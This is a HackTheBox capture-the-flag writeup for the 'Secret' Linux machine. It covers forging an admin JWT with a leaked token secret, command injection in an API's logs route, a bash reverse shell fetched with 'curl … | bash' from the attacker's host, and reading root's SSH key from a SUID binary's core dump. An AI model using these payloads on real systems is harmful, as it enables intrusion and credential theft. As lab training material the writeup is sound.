---
title: "Secret HackTheBox Writeup: JWT Abuse and Core Dump Analysis"
description: >-
  Secret HackTheBox Easy Linux machine writeup covering Code Analysis, Abusing
  an API, Json Web Tokens (JWT), Abusing/Leveraging Core Dump (Privilege
  Escalation), with practical enumeration, exploitatio
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - secret
  - code-analysis
  - abusing-an-api
  - json-web-tokens-jwt
  - penetration-testing
  - privilege-escalation
---

# Secret

{% embed url="https://app.hackthebox.com/machines/408" %}

{% hint style="warning" %}
**Skills**:

* Code Analysis
* Abusing an API
* Json Web Tokens (JWT)
* Abusing/Leveraging Core Dump (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1227).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (1228).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.120 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1229).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (80,22,3000)

<figure><img src="../../../.gitbook/assets/image (1230).png" alt="" width="563"><figcaption></figcaption></figure>

Port version scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80,22,3000 10.10.11.120 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1231).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, we insert the domain name associated with its IP address into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/image (1232).png" alt="" width="563"><figcaption></figcaption></figure>

> **Observation**: The same website is accessible on ports 80 and 3000.

<figure><img src="../../../.gitbook/assets/image (1233).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1234).png" alt=""><figcaption></figcaption></figure>

**Directory search:**

We use Gobuster to search directories on the site:

```bash
gobuster dir -u http://secret.htb -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (1235).png" alt=""><figcaption></figcaption></figure>

## Register an API User

In the "docs" section we find instructions for registering a user. Example for user “jordan”:

<figure><img src="../../../.gitbook/assets/image (1236).png" alt=""><figcaption></figcaption></figure>

```json
curl -s -X POST http://secret.htb:3000/api/user/register -H "Content-Type: application/json" -d '{
    "name": "jordan",
    "email": "jordan@htb.com",
    "password": "jordan"
}' ; echo
```

<figure><img src="../../../.gitbook/assets/image (1237).png" alt=""><figcaption></figcaption></figure>

## Authentication API

To connect:

```json
curl -s -X POST http://secret.htb:3000/api/user/login -H "Content-Type: application/json" -d '{
    "email": "jordan@htb.com",
    "password": "jordan"
}' ; echo
```

This returns us an authentication token (`auth-token`).

`eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoiam9yZGFuIiwiZW1haWwiOiJqb3JkYW5AaHRiLmNvbSIsImlhdCI6MTczMDI3ODEyM30.z6quBZ6bTMSrkl7NxIfLEL0gUw6Wjvm3HWdnlhZBUoQ`

<figure><img src="../../../.gitbook/assets/image (1239).png" alt=""><figcaption></figcaption></figure>

### Checking the default Json Body

<figure><img src="../../../.gitbook/assets/image (1240).png" alt="" width="563"><figcaption></figcaption></figure>

`email: "root@dasith.works"`

`password: "Kekc8swFgD6zU"`

<figure><img src="../../../.gitbook/assets/image (1241).png" alt=""><figcaption></figcaption></figure>

### Vulnerability check [JSON Web Token](/broken/pages/p5fXFRNhn9QYVAwv9zEL)

Use a site to decode the JWT to read and manipulate its contents.

> **Note**: The JWT token should be invalid. By modifying the "name" and "email" fields for those of an administrator:

{% embed url="https://jwt.io/" %}

<figure><img src="../../../.gitbook/assets/image (1242).png" alt=""><figcaption></figcaption></figure>

`"name": "theadmin",`

`"email": "root@dasith.works",`

`eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.yn6hXmpBxrfb5TMDY4_6zirckzlhnQP_L_YWb4wL2Ug`

<figure><img src="../../../.gitbook/assets/image (1243).png" alt=""><figcaption></figcaption></figure>

### Attempting to access a private API:

Trying to connect to a private API using the modified JWT:

{% code overflow="wrap" %}
```bash
curl -s -X GET "http://secret.htb:3000/api/priv" -H "auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.yn6hXmpBxrfb5TMDY4_6zirckzlhnQP_L_YWb4wL2Ug" | jq
```
{% endcode %}

We receive an "invalid token" message.

<figure><img src="../../../.gitbook/assets/{1D99F76B-6CBA-48D0-80E0-5D74C6B26617}.png" alt="" width="563"><figcaption></figcaption></figure>

With our own JWT we have access as a normal user:

{% code overflow="wrap" %}
```bash
curl -s -X GET "http://secret.htb:3000/api/priv" -H "auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoiam9yZGFuIiwiZW1haWwiOiJqb3JkYW5AaHRiLmNvbSIsImlhdCI6MTczMDI3ODEyM30.z6quBZ6bTMSrkl7NxIfLEL0gUw6Wjvm3HWdnlhZBUoQ" | jq
```
{% endcode %}

We receive a message "You are normal user".

<figure><img src="../../../.gitbook/assets/image (1245).png" alt=""><figcaption></figcaption></figure>

## Enumeration of API routes with Wfuzz

Use Wfuzz to explore available routes:

{% code fullWidth="true" %}
```bash
wfuzz -c --hh=93 --hc 404 -t 200 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt http://secret.htb/api/FUZZ
```
{% endcode %}

New discovery: the `/api/logs` route.

<figure><img src="../../../.gitbook/assets/image (1246).png" alt=""><figcaption></figcaption></figure>

## Source code analysis

The web page provides an option to download the source code.

<figure><img src="../../../.gitbook/assets/{AA2DE895-8736-431D-9366-232BCBCEA8FC}.png" alt="" width="563"><figcaption></figcaption></figure>

> **Trouvailles** :

* A `.env` file containing a `token_secret` with the value "secret".

<figure><img src="../../../.gitbook/assets/image (1248).png" alt=""><figcaption></figcaption></figure>

A `.git` folder with a commit indicating the deletion of file `.env`.

<figure><img src="../../../.gitbook/assets/image (1250).png" alt=""><figcaption></figcaption></figure>

The old deleted `token_secret` is found:

`gXr67TtoQL8TShUc8XYsK2HvsBYfyQSFCFZe4MQp7gRpFuMkKjcM72CNQN4fMfbZEKx4i7YiWuNAkmuTcdEriCMm9vPAYkhpwPTiuVwVhvwE`

<figure><img src="../../../.gitbook/assets/image (1251).png" alt=""><figcaption></figcaption></figure>

Use this old `token_secret` to sign a JWT with admin information, and access the private API:

`eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.9YpH72pzpIjqRjc8EYBKhjLgmwjhetzpbDfVgXDzQi8`

<figure><img src="../../../.gitbook/assets/image (1252).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```bash
curl -s -X GET "http://secret.htb:3000/api/priv" -H "auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.9YpH72pzpIjqRjc8EYBKhjLgmwjhetzpbDfVgXDzQi8" | jq
```
{% endcode %}

> **Result**: Welcome message as admin: "welcome back admin".

<figure><img src="../../../.gitbook/assets/image (1253).png" alt=""><figcaption></figcaption></figure>

Finally, by running the `/api/logs` route, the following content is displayed:

```json
"cmd": "git log --oneline undefined"
```

<figure><img src="../../../.gitbook/assets/image (1254).png" alt=""><figcaption></figcaption></figure>

By examining the `privitate.js` file and analyzing the code, we see that:

<figure><img src="../../../.gitbook/assets/image (2313).png" alt=""><figcaption></figcaption></figure>

## Vulnerability RCE:

{% hint style="info" %}
This code has a security issue due to command injection. Because `file` comes from the query parameters and is inserted directly into the terminal command, a malicious user could modify `file` to execute other commands. The function of this route is to execute the `git log --oneline [file]` command on the system, where `[file]` is a specific file requested in the request's query parameter.
{% endhint %}

Here is an example `curl` command that attempts to inject `id`:

{% code overflow="wrap" %}
```bash
curl -s -X GET "http://secret.htb:3000/api/logs?file=/etc/passwd;id" -H "auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.9YpH72pzpIjqRjc8EYBKhjLgmwjhetzpbDfVgXDzQi8" | jq
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2315).png" alt=""><figcaption></figcaption></figure>

#### We will run a reverse shell:

1. Create a `index.html` file on our machine and create a web server with the following content:

```html
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.6/4444 0>&1
```

2. Next, listen on port 4444:

```bash
nc -nlvp 4444
```

Run an injection with `curl` on our web server:

{% code overflow="wrap" %}
```bash
curl -s -X GET -G "http://secret.htb:3000/api/logs" -H "auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2NzIxZjE5ZmQ4YWMzZTA0NjMxZjc4NmQiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InJvb3RAZGFzaXRoLndvcmtzIiwiaWF0IjoxNzMwMjc4MTIzfQ.9YpH72pzpIjqRjc8EYBKhjLgmwjhetzpbDfVgXDzQi8" --data-urlencode "file=/etc/passwd;curl 10.10.14.6 | bash" | jq
```
{% endcode %}

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2316).png" alt=""><figcaption></figcaption></figure></div>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2317).png" alt=""><figcaption></figcaption></figure>

**Terminal Handling:**/ Once you have access to the Linux server, here are the commands to run for efficient processing in the terminal:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

#### Stabilize the shell for more comfortable work. <a href="#stabilize-the-shell" id="stabilize-the-shell"></a>

## Privilege Escalation (SUID)

With the following command we check if our user **has SUID privileges**:

```bash
find / -perm -4000 2>/dev/null
```

We find a rare file located at `/opt/count`, whose owner is `root`.

<figure><img src="../../../.gitbook/assets/image (2319).png" alt=""><figcaption></figcaption></figure>

When running this binary, it asks us to provide a file, then it lists the total number of characters, words and lines. This script will read the contents of the file and then display its properties.

<figure><img src="../../../.gitbook/assets/image (2320).png" alt="" width="563"><figcaption></figcaption></figure>

### Core Dump Binary

By examining the source code, we can observe that a core dump is generated, temporarily storing the contents in case of an error.

<figure><img src="../../../.gitbook/assets/image (2321).png" alt=""><figcaption></figcaption></figure>

Errors are saved in the `/var/crash` directory. Here's how to create a core dump:

1.  **Enter the name of the file or directory:**

    ```bash
    Enter source file/directory name: /root/.ssh/id_rsa
    ```

_(SSH root key)_ 2. **Save results to a file?**

````
```css
Save results to a file? [y/N]: ^Z
```
````

_(Put to background)_ 3. **Get the PID:**

````
```bash
ps
```

_(Copier le PID)_
````

4\. **Tuer le processus :**

````
```bash
kill -BUS 'PID'
```
````

5\. **Rerun the binary:**

````
```bash
fg
```
````

6\. **Check core dumps directory:**

````
```bash
ls -l /var/crash
```
````

_(A new file appears: `_opt_count.1000.crash`)_

<figure><img src="../../../.gitbook/assets/image (2322).png" alt=""><figcaption></figcaption></figure>

We now have a base64 core dump containing root's SSH key.

<figure><img src="../../../.gitbook/assets/image (2323).png" alt=""><figcaption></figcaption></figure>

### Apport-umpack

To extract the information, we will use `apport-unpack`:

```bash
apport-unpack /var/crash/_opt_count.1000.crash /tmp/ssh
```

Next, we'll list the contents of the file in `/tmp/ssh/coredump` using `strings`:

<figure><img src="../../../.gitbook/assets/image (2324).png" alt=""><figcaption></figcaption></figure>

We find the SSH root key

<figure><img src="../../../.gitbook/assets/image (2325).png" alt=""><figcaption></figcaption></figure>

### SSH connection

Once we have created the `id_rsa` file with permissions 600, we can connect via SSH:

```bash
ssh root@10.10.11.120 -i id_rsa
```

<figure><img src="../../../.gitbook/assets/image (2326).png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (2327).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{7BF63289-F544-42DA-953D-EDB41888B53C}.png" alt="" width="529"><figcaption></figcaption></figure>
